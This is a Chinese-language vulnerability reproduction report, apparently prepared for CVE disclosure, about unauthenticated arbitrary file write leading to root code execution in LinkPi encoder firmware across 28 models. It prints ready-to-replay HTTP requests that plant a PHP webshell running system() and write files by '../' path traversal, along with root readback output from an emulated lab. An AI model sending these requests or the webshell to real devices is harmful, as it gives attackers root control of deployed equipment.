# VULN-relay-saveconfigfile-filewrite-rce —— LinkPi 20260930 多机型（28/28 机型 PASS，一 ID 一根因）：`relay.php` 未认证任意文件写入（`Conf::saveConfigFile` → 写 PHP webshell → root RCE，`../` 可出 `/link/`）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（28/28，均 PASS）**：ahd01, c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-relay-saveconfigfile-filewrite-rce.py`、`evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap` 取自该机型
- **证据**：`evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`（88 帧，sha256 `6259a82cf1eea0e2513fccfd7f99823cc65670736056d1a27e4c63efbd57940b`，nonce `RV-3811bb2ce3cb0b344bdbe042`）；`poc/VULN-relay-saveconfigfile-filewrite-rce.py`
- **估计严重度**：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 受影响机型与逐机型证据（28/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | ahd01 | HI3516CV610 | PASS | 2026-12-20T01:53:16Z | 88 | GET /fwprobe_4f07cab0.php?c=id -> 'FWPROBE_RV-28b8a0527a8106d51d607a79_4f07cab0\|REMOTE=192.168.65.1\|uid=0(root) gid=0(audio) groups=0(a'; client 192.168.65.1; traversal /usb/fwprobe_trav_4f07cab0.txt -> 'FWPROBE_RV-28b8a0527a8106d51d607a79_4f07' |
| 2 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:34:03Z | 88 | GET /fwprobe_3d6e9b6a.php?c=id -> 'FWPROBE_RV-f063d000c6f3e8c981197906_3d6e9b6a\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_3d6e9b6a.txt -> 'FWPROBE_RV-f063d000c6f3e8c981197906_3d6e' |
| 3 | dec2 | SS626V100 | PASS | 2026-12-20T03:33:00Z | 88 | GET /fwprobe_9782e952.php?c=id -> 'FWPROBE_RV-c95693d8c6ddb987bc1a3f14_9782e952\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_9782e952.txt -> 'FWPROBE_RV-c95693d8c6ddb987bc1a3f14_9782' |
| 4 | dp01 | SS524V100 | PASS | 2026-12-20T02:43:28Z | 88 | GET /fwprobe_e34dcb16.php?c=id -> 'FWPROBE_RV-074059edf8a73f87e2adba2a_e34dcb16\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_e34dcb16.txt -> 'FWPROBE_RV-074059edf8a73f87e2adba2a_e34d' |
| 5 | enc1 | HI3520DV400 | PASS | 2026-12-19T15:38:04Z | 88 | GET /fwprobe_809abe0d.php?c=id -> 'FWPROBE_RV-ba2118e09c8d975714ff1fa4_809abe0d\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_809abe0d.txt -> 'FWPROBE_RV-ba2118e09c8d975714ff1fa4_809a' |
| 6 | enc1pro | SS928V100 | PASS | 2026-12-20T03:15:18Z | 88 | GET /fwprobe_e2ddfece.php?c=id -> 'FWPROBE_RV-b625798c9104176c6a5e01d9_e2ddfece\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_e2ddfece.txt -> 'FWPROBE_RV-b625798c9104176c6a5e01d9_e2dd' |
| 7 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:10:45Z | 88 | GET /fwprobe_40251690.php?c=id -> 'FWPROBE_RV-d97a88a1399841ec90a4c3e2_40251690\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_40251690.txt -> 'FWPROBE_RV-d97a88a1399841ec90a4c3e2_4025' |
| 8 | enc1v3 | SS524V100 | PASS | 2026-12-20T01:24:11Z | 88 | GET /fwprobe_f6b69f49.php?c=id -> 'FWPROBE_...\|REMOTE=192.168.65.1\|uid=0(root)...'; traversal file readback via /usb/ 200 |
| 9 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:07:50Z | 88 | GET /fwprobe_b720a113.php?c=id -> 'FWPROBE_RV-b746c5208c029450b30dcc29_b720a113\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_b720a113.txt -> 'FWPROBE_RV-b746c5208c029450b30dcc29_b720' |
| 10 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:11:44Z | 88 | GET /fwprobe_1ef0bc1a.php?c=id -> 'FWPROBE_RV-38e673c833d8eee4c2d4106d_1ef0bc1a\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_1ef0bc1a.txt -> 'FWPROBE_RV-38e673c833d8eee4c2d4106d_1ef0' |
| 11 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:46Z | 88 | GET /fwprobe_c14f50bf.php?c=id -> 'FWPROBE_RV-f5706a9bfbe8d1c1fa064769_c14f50bf\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_c14f50bf.txt -> 'FWPROBE_RV-f5706a9bfbe8d1c1fa064769_c14f' |
| 12 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 88 | GET /fwprobe_3dd569d9.php?c=id -> 'FWPROBE_RV-3811bb2ce3cb0b344bdbe042_3dd569d9\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_3dd569d9.txt -> 'FWPROBE_RV-3811bb2ce3cb0b344bdbe042_3dd5' |
| 13 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:23:19Z | 88 | GET /fwprobe_0d3adbb5.php?c=id -> 'FWPROBE_RV-275abe7a22a85511bf9d5cfe_0d3adbb5\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_0d3adbb5.txt -> 'FWPROBE_RV-275abe7a22a85511bf9d5cfe_0d3a' |
| 14 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T02:51:25Z | 88 | GET /fwprobe_d90a5aa4.php?c=id -> 'FWPROBE_RV-47dd18e95cdf9930b8d2013a_d90a5aa4\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_d90a5aa4.txt -> 'FWPROBE_RV-47dd18e95cdf9930b8d2013a_d90a' |
| 15 | enc4s | SS524V100 | PASS | 2026-12-20T02:28:20Z | 88 | GET /fwprobe_08ba4491.php?c=id -> 'FWPROBE_RV-ae5662a45a611f7f439c7047_08ba4491\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_08ba4491.txt -> 'FWPROBE_RV-ae5662a45a611f7f439c7047_08ba' |
| 16 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 88 | GET /fwprobe_90ff6f8a.php?c=id -> 'FWPROBE_RV-7a351c6301d829e81f52d484_90ff6f8a\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_90ff6f8a.txt -> 'FWPROBE_RV-7a351c6301d829e81f52d484_90ff' |
| 17 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:20:50Z | 88 | GET /fwprobe_1999255d.php?c=id -> 'FWPROBE_RV-6872f64c187cc9ad3e2657df_1999255d\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_1999255d.txt -> 'FWPROBE_RV-6872f64c187cc9ad3e2657df_1999' |
| 18 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 88 | GET /fwprobe_a4729e04.php?c=id -> 'FWPROBE_RV-e2ed0b8a07538b977886806e_a4729e04\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_a4729e04.txt -> 'FWPROBE_RV-e2ed0b8a07538b977886806e_a472' |
| 19 | enc8 | SS528V100 | PASS | 2026-12-20T02:56:11Z | 88 | GET /fwprobe_1e68402e.php?c=id -> 'FWPROBE_RV-51913bfa377f0993489c313e_1e68402e\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_1e68402e.txt -> 'FWPROBE_RV-51913bfa377f0993489c313e_1e68' |
| 20 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:18:29Z | 88 | GET /fwprobe_5614a2f3.php?c=id -> 'FWPROBE_RV-75a0a37cf8546921a4bdbf49_5614a2f3\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_5614a2f3.txt -> 'FWPROBE_RV-75a0a37cf8546921a4bdbf49_5614' |
| 21 | encs1 | SS524V100 | PASS | 2026-12-20T02:32:32Z | 88 | GET /fwprobe_63b5b6a7.php?c=id -> 'FWPROBE_...\|REMOTE=192.168.65.1\|uid=0(root)...'; traversal file readback via /usb/ 200 |
| 22 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:56Z | 88 | GET /fwprobe_ff5b40f1.php?c=id -> 'FWPROBE_RV-b868e7f65036018ae4870bec_ff5b40f1\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_ff5b40f1.txt -> 'FWPROBE_RV-b868e7f65036018ae4870bec_ff5b' |
| 23 | encsh | HI3521DV100 | PASS | 2026-12-20T02:03:48Z | 88 | GET /fwprobe_05d02c4e.php?c=id -> 'FWPROBE_RV-3162ef5694dc8eba0ff098de_05d02c4e\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_05d02c4e.txt -> 'FWPROBE_RV-3162ef5694dc8eba0ff098de_05d0' |
| 24 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:34Z | 88 | GET /fwprobe_816006f7.php?c=id -> 'FWPROBE_RV-237bab872138ec307643a81e_816006f7\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_816006f7.txt -> 'FWPROBE_RV-237bab872138ec307643a81e_8160' |
| 25 | mini | HI3516CV610 | PASS | 2026-12-20T01:35:34Z | 88 | GET /fwprobe_1aff9852.php?c=id -> 'FWPROBE_RV-49c0bc6df66e082fb21af083_1aff9852\|REMOTE=192.168.65.1\|uid=0(root) gid=0(audio) groups=0(a'; client 192.168.65.1; traversal /usb/fwprobe_trav_1aff9852.txt -> 'FWPROBE_RV-49c0bc6df66e082fb21af083_1aff' |
| 26 | rec1 | SS524V100 | PASS | 2026-12-20T02:44:29Z | 88 | GET /fwprobe_14207fec.php?c=id -> 'FWPROBE_RV-f7b65576550fff056106d680_14207fec\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_14207fec.txt -> 'FWPROBE_RV-f7b65576550fff056106d680_1420' |
| 27 | uvc2 | SS524V100 | PASS | 2026-12-20T02:39:50Z | 88 | GET /fwprobe_873ea804.php?c=id -> 'FWPROBE_RV-0d5ea6db187dde8921feee97_873ea804\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_873ea804.txt -> 'FWPROBE_RV-0d5ea6db187dde8921feee97_873e' |
| 28 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 88 | GET /fwprobe_60e13ff8.php?c=id -> 'FWPROBE_RV-d537d47d312232f5991ed06f_60e13ff8\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_60e13ff8.txt -> 'FWPROBE_RV-d537d47d312232f5991ed06f_60e1' |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/webflex/link/ctx/conf.php` `Conf::saveConfigFile()`
- 根因：
  - `relay.php` 未鉴权派发；`saveConfigFile` 把 `file` 参数直接拼在 `/link/` 后作为 `file_put_contents` 目标，`data` 整段作为内容，无路径规范化、无扩展名限制。
  - php-fpm 以 root 运行，写入 `/link/webflex/<x>.php` 即可执行任意命令；`../` 可写到 `/link/` 之外（如 `/root/usb/`，经 `/usb/` alias 可访问）。
- 触发：未认证 `POST /link/relay.php conf/saveConfigFile`：`../webflex/fwprobe_<x>.php` + PHP 代码 → `GET /fwprobe_<x>.php?c=id`；另一路径 `../root/usb/fwprobe_trav_<x>.txt` → `GET /usb/fwprobe_trav_<x>.txt`。
- 可观察现象（实测）：
  - 对照：触发前两个文件均 404；`/dashboard.php` 302。
  - 写入 PHP 后 `GET /fwprobe_1ef0bc1a.php?c=id` 返回 `FWPROBE_RV-...|REMOTE=192.168.65.1|uid=0(root)`。
  - 穿越路径 `../root/usb/...` 经 `/usb/` 读回成功（200）。
- 证据：`evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`（88 帧，sha256 `6259a82cf1eea0e2513fccfd7f99823cc65670736056d1a27e4c63efbd57940b`）、`poc/VULN-relay-saveconfigfile-filewrite-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/link/webflex` 可写、php-fpm 以 root 运行、`/root/usb` 存在且 nginx `/usb/` alias 启用（默认镜像即满足）。
- 触发条件：访问 Web 端口 80；`/link/relay.php` 在 web root 下，nginx 直接可达。不依赖会话、不依赖上传接口。
- 与已交付条目的关系：入口是同一个未鉴权 relay 派发器（CVE-2026-155911）；本条是独立 sink（`file_put_contents`）与独立利用链，非参数重放。
- 同一派发器下还发现的注入 sink（与 CVE-2026-155911 同类的命令注入，见 `VULN-relay-ctx-cmdinj-multi`）：`conf/setFlipValue`、`conf/updateTimezoneConf`、`system/systemNetTest`、`system/formatDisk`、`system/tailscale` 等。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-saveconfigfile-filewrite-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-saveconfigfile-filewrite-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /fwprobe_3dd569d9.php` | 404 |  |
| 29 | `GET /usb/fwprobe_trav_3dd569d9.txt` | 404 | 153 |
| 42 | `POST /link/relay.php` | 200 |  |
| 55 | `GET /fwprobe_3dd569d9.php?c=id` | 200 |  |
| 68 | `POST /link/relay.php` | 200 |  |
| 81 | `GET /usb/fwprobe_trav_3dd569d9.txt` | 200 | 44 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3811bb2ce3cb0b344bdbe042
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=edb4cb8826838f698ef6e39e58928fcf; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /fwprobe_<hex>.php` → 404

```http
GET /fwprobe_3dd569d9.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3811bb2ce3cb0b344bdbe042
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `webflex/fwprobe_<hex>.php`（任意文件写）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 231
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3811bb2ce3cb0b344bdbe042
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "webflex/fwprobe_3dd569d9.php", "data": "<?php echo \"FWPROBE_RV-3811bb2ce3cb0b344bdbe042_3dd569d9|REMOTE=\" . $_SERVER[\"REMOTE_ADDR\"] . \"|\"; system($_GET[\"c\"] ?? \"id\"); ?>"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 4 步：读回：`GET /fwprobe_<hex>.php?c=id` → 200，`uid=0(root)`

```http
GET /fwprobe_3dd569d9.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3811bb2ce3cb0b344bdbe042
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

FWPROBE_RV-3811bb2ce3cb0b344bdbe042_3dd569d9|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 5 步：路径穿越：同一方法写 `../root/usb/fwprobe_trav_<hex>.txt`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 145
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3811bb2ce3cb0b344bdbe042
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "../root/usb/fwprobe_trav_3dd569d9.txt", "data": "FWPROBE_RV-3811bb2ce3cb0b344bdbe042_3dd569d9"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 6 步：读回：`GET /usb/fwprobe_trav_<hex>.txt` → 200

```http
GET /usb/fwprobe_trav_3dd569d9.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3811bb2ce3cb0b344bdbe042
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

FWPROBE_RV-3811bb2ce3cb0b344bdbe042_3dd569d9
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`：**88 帧**；sha256 `6259a82cf1eea0e2513fccfd7f99823cc65670736056d1a27e4c63efbd57940b`
- nonce：`RV-3811bb2ce3cb0b344bdbe042`（MANIFEST 同名；PCAP 原始字节出现 **11** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57882`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (auth gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /fwprobe_3dd569d9.php and /usb/fwprobe_trav_3dd569d9.txt are 404 before trigger: HTTP php=404 usb=404` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile accepted without session: HTTP 200 result='OK' body[:120]='{\n    "result": "OK"\n}'` |
| PASS | `readback: GET /fwprobe_3dd569d9.php?c=id runs as root and echoes run marker: HTTP 200 body='FWPROBE_RV-3811bb2ce3cb0b344bdbe042_3dd569d9/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: request reaches PHP from a non-loopback client: REMOTE_ADDR='192.168.65.1'` |
| PASS | `traversal: path ../root/usb/fwprobe_trav_3dd569d9.txt escapes /link/ and is served via /usb/: trigger HTTP 200 readback HTTP 200 body='FWPROBE_RV-3811bb2ce3cb0b344bdbe042_3dd569d9'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 写入 `/link/` 之外其它目录（如 `/usr`、`/etc`）的可写性未逐条测。
- 真机重启后的持久化（webshell 在 webflex，落在 rootfs/overlay）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`
